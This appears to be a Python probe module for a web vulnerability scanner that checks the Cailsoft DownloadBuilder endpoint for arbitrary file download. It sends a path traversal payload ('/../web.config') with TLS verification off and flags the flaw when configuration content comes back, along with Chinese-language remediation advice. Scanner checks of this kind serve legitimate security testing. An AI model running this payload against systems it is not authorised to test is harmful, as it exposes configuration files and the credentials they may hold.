import requests
from requests.exceptions import RequestException
from urllib3.exceptions import InsecureRequestWarning

from web_probe_base import BaseWebProbe, WebProbeContext, WebVulnResult

requests.packages.urllib3.disable_warnings(category=InsecureRequestWarning)


class CailsoftDownloadBuilderProbe(BaseWebProbe):
    vuln_id = "Cailsoft-DownloadBuilder-filedownload"
    name = "Cailsoft DownloadBuilder 任意文件下载"
    severity = "high"

    def match(self, context: WebProbeContext) -> bool:
        return True  # 由 run 自行验证

    def run(self, context: WebProbeContext) -> list[WebVulnResult]:
        base_url = context.target.url
        if not base_url.startswith(("http://", "https://")):
            base_url = f"http://{base_url}"

        attack_url = base_url.rstrip("/") + "/BaseModule/ReportManage/DownloadBuilder?filename=/../web.config"
        try:
            resp = requests.get(attack_url, timeout=10, verify=False)
        except RequestException:
            return []

        if resp.status_code == 200 and "configSections" in resp.text:
            return [
                WebVulnResult(
                    vuln_id=self.vuln_id,
                    name=self.name,
                    severity=self.severity,
                    url=attack_url,
                    param="filename",
                    description="Cailsoft 企业管理系统 DownloadBuilder 接口存在任意文件下载，可读取 web.config 等敏感文件。",
                    payload="/../web.config",
                    request_raw=f"GET {attack_url}",
                    response_raw=resp.text[:400],
                    remediation="升级至官方修复版本，或在 Web 服务器增加路径过滤规则。",
                )
            ]
        return []

